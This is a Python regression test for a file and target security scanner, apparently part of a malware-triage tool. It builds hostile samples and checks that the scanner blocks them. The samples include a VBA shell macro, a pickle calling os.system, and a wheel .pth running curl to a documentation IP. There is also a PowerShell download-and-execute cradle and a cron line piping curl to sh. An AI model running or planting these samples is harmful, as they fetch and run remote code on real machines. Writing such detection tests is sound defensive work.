"""verify_input_families.py -- non-APK input families work through `scan` and workspace scan.

Regression coverage for the gaps found by the multi-family sweep:
  1. `universal_artifact_router.auto_deep_scan` handles document, email, EVM,
     ML pickle, SVG, wheel, RTF and live-ref inputs (not only APK/PE).
  2. `scan_driver.analyze` accepts non-file targets (URL, domain, IP, hf://)
     and returns the 4-key envelope instead of raising on `Path(...)`.
  3. `scan_driver.analyze` falls back to the universal router for domains the
     closed-vocabulary intent router has no goal for (eml/rtf/artifact) and
     routes package archives (.whl) through the package ecosystem scanner.
  4. `workspace_sept_deep_scanner.scan_workspace` audits scripts, documents,
     RTF, email and packages per file and reflects blocks in the workspace verdict.
"""
from __future__ import annotations

import io
import json
import os
import shutil
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

# Standalone runs must never append runtime rows to the repo latency ledger.
_ledger_env = os.environ.get("REWB_LATENCY_LEDGER") or os.environ.get("REWB_COST__LEDGER_PATH")
if not _ledger_env or not Path(_ledger_env).is_file() or Path(_ledger_env).stat().st_size == 0:
    _iso = Path(tempfile.mkdtemp(prefix="tg_verify_ledger_"))
    _src = HERE / "latency_ledger.jsonl"
    if _src.is_file():
        shutil.copy2(_src, _iso / "ledger.jsonl")
        os.environ["REWB_LATENCY_LEDGER"] = str(_iso / "ledger.jsonl")
    os.environ.setdefault("REWB_STATE_DIR", str(_iso / "state"))

import scan_driver as sd  # noqa: E402
import universal_artifact_router as uar  # noqa: E402
import workspace_sept_deep_scanner as wsde  # noqa: E402


def _rules(result: dict) -> list[str]:
    fi = result.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _rules_from_scan(env: dict) -> list[str]:
    items = env.get("findings") or []
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _zip_bytes(entries: list[tuple[str, bytes | str]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _tar_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def main() -> None:
    checks: dict[str, object] = {}
    with tempfile.TemporaryDirectory(prefix="tg_input_families_") as tmp:
        root = Path(tmp)

        docm = root / "a.docm"
        docm.write_bytes(
            _zip_bytes(
                [
                    ("[Content_Types].xml", "<Types/>"),
                    ("word/document.xml", "<x/>"),
                    (
                        "word/vbaProject.bin",
                        b'Sub AutoOpen()\nShell "cmd.exe /c calc"\nEnd Sub\n',
                    ),
                ]
            )
        )
        eml = root / "a.eml"
        eml.write_bytes(
            b"From: a@evil.example\r\nTo: b@example.com\r\nSubject: Verify your account\r\n"
            b"Received-SPF: fail\r\nAuthentication-Results: spf=fail dkim=fail\r\n"
            b"MIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n"
            b'<a href="http://198.51.100.77/login">verify</a>\r\n'
        )
        sol = root / "a.sol"
        sol.write_text(
            "pragma solidity ^0.8.0;\n"
            "contract V { mapping(address=>uint) b; function withdraw(){ "
            "(bool ok,) = msg.sender.call{value: address(this).balance}(\"\"); } }\n",
            encoding="utf-8",
        )
        pkl = root / "a.pkl"
        pkl.write_bytes(b"\x80\x04cos\nsystem\n(S'calc'\ntR.")
        svg = root / "a.svg"
        svg.write_text(
            '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>\n',
            encoding="utf-8",
        )
        whl = root / "a.whl"
        whl.write_bytes(
            _zip_bytes([("evil.pth", "import os; os.system('curl http://198.51.100.77/x')\n")])
        )
        rtf = root / "a.rtf"
        rtf.write_bytes(
            b"{\\rtf1\\ansi{\\object\\objautlink\\objupdate{\\*\\objdata "
            + (b"MZ" + b"\x90" * 200).hex().encode()
            + b"}}}"
        )
        ps1 = root / "a.ps1"
        ps1.write_text(
            "IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.77/a.ps1')\n",
            encoding="utf-8",
        )
        tar_path = root / "layer.tar"
        tar_path.write_bytes(
            _tar_bytes([("etc/cron.d/evil", b"@reboot root curl http://198.51.100.77/x|sh\n")])
        )

        # 1. universal router across families
        family_expectations = {
            docm: "doc.ooxml.vba_macro_with_shell",
            eml: "email.auth.spf_dkim_dmarc_fail",
            sol: "evm.sol.hidden_mint_or_owner_drain",
            pkl: "ml.pickle.dangerous_global_exec",
            svg: "markup.svg.script_or_event_xss",
            whl: "pkg.whl.pth_code_exec",
            rtf: "rtf.active_object",
            ps1: "script.ps1.encoded_exec",
        }
        uar_results: dict[str, list[str]] = {}
        for path, expected_rule in family_expectations.items():
            res = uar.auto_deep_scan(str(path), budget_s=15.0, profile="balanced")
            rules = _rules(res)
            uar_results[path.name] = rules
            checks[f"uar_{path.name}_ok"] = (
                expected_rule in rules
                and (res.get("verdict") or {}).get("decision") == "block"
            )
        res_tar = uar.auto_deep_scan(str(tar_path), budget_s=15.0, profile="balanced")
        checks["uar_tar_returns_envelope"] = (
            "route_family" in res_tar
            and isinstance((res_tar.get("verdict") or {}).get("decision"), str)
        )

        # 2. non-file targets through scan_driver.analyze -> 4-key envelope
        non_file_cases = {
            "url": ("https://example.com/login", "web_url"),
            "domain": ("example.com", "network_target"),
            "ip": ("198.51.100.77", "network_target"),
            "hf_ref": ("hf://nvldia/stealer", "live_ref"),
            "workspace": (str(root), "workspace"),
        }
        for label, (target, expected_route) in non_file_cases.items():
            env = sd.analyze(target, ask="is this safe?")
            keys = set(env.keys())
            checks[f"scan_{label}_envelope"] = keys == {
                "execution",
                "findings",
                "route",
                "verdict",
            }
            checks[f"scan_{label}_route"] = (env.get("route") or {}).get("domain") == expected_route
        hf_env = sd.analyze("hf://nvldia/stealer", ask="is this safe?")
        checks["scan_hf_blocks"] = (
            (hf_env.get("verdict") or {}).get("decision") == "block"
            and "ref.hf.typosquat_or_malicious_repo" in _rules_from_scan(hf_env)
        )
        missing = sd.analyze(str(root / "does_not_exist.exe"), ask="is this safe?")
        checks["scan_missing_file_inconclusive"] = (
            (missing.get("verdict") or {}).get("decision") == "inconclusive"
            and "target.not_found" in (missing.get("verdict") or {}).get("reasons", [])
        )

        # 3. file fallback from intent router (eml/rtf/artifact) + package route
        scan_expectations = {
            eml: "email.auth.spf_dkim_dmarc_fail",
            rtf: "rtf.active_object",
            sol: "evm.sol.hidden_mint_or_owner_drain",
            pkl: "ml.pickle.dangerous_global_exec",
            whl: "pkg.whl.pth_code_exec",
            ps1: "script.ps1.encoded_exec",
        }
        for path, expected_rule in scan_expectations.items():
            env = sd.analyze(str(path), ask="is this safe?")
            checks[f"scan_{path.name}_block"] = (
                (env.get("verdict") or {}).get("decision") == "block"
                and expected_rule in _rules_from_scan(env)
                and (env.get("execution") or {}).get("plan_status") == "ok"
            )

        # 4. workspace scanner audits scripts / docs / RTF / email / packages
        wsdir = root / "ws"
        wsdir.mkdir()
        (wsdir / "a.ps1").write_bytes(ps1.read_bytes())
        (wsdir / "a.rtf").write_bytes(rtf.read_bytes())
        (wsdir / "a.eml").write_bytes(eml.read_bytes())
        (wsdir / "a.whl").write_bytes(whl.read_bytes())
        (wsdir / "a.docm").write_bytes(docm.read_bytes())
        ws_report = wsde.scan_workspace(str(wsdir))
        by_name = {Path(e["path"]).name: e for e in ws_report.get("results", [])}
        ws_rules = {
            name: [str(f.get("rule")) for f in (entry.get("findings") or [])]
            for name, entry in by_name.items()
        }
        checks["workspace_scan_present"] = set(by_name) == {
            "a.ps1",
            "a.rtf",
            "a.eml",
            "a.whl",
            "a.docm",
        }
        checks["workspace_ps1_block"] = (
            by_name.get("a.ps1", {}).get("decision") == "block"
            and "script.ps1.encoded_exec" in ws_rules.get("a.ps1", [])
        )
        checks["workspace_rtf_block"] = (
            by_name.get("a.rtf", {}).get("decision") == "block"
            and "rtf.active_object" in ws_rules.get("a.rtf", [])
        )
        checks["workspace_email_block"] = (
            by_name.get("a.eml", {}).get("decision") == "block"
            and "email.auth.spf_dkim_dmarc_fail" in ws_rules.get("a.eml", [])
        )
        checks["workspace_whl_block"] = (
            by_name.get("a.whl", {}).get("decision") == "block"
            and "pkg.whl.pth_code_exec" in ws_rules.get("a.whl", [])
        )
        checks["workspace_docm_block"] = (
            by_name.get("a.docm", {}).get("decision") == "block"
            and "doc.ooxml.vba_macro_with_shell" in ws_rules.get("a.docm", [])
        )
        checks["workspace_verdict_block"] = ws_report.get("decision") == "block"
        checks["pii_free"] = (
            "Users\\" not in json.dumps(ws_report, ensure_ascii=False)
            and "/home/" not in json.dumps(ws_report, ensure_ascii=False)
        )

    gate_keys = [k for k in checks if k != "pii_free"]
    gate_keys.append("pii_free")
    print(json.dumps(checks, indent=2, ensure_ascii=False))
    print(f"\nPASS={all(bool(checks[k]) for k in gate_keys)}")


if __name__ == "__main__":
    main()
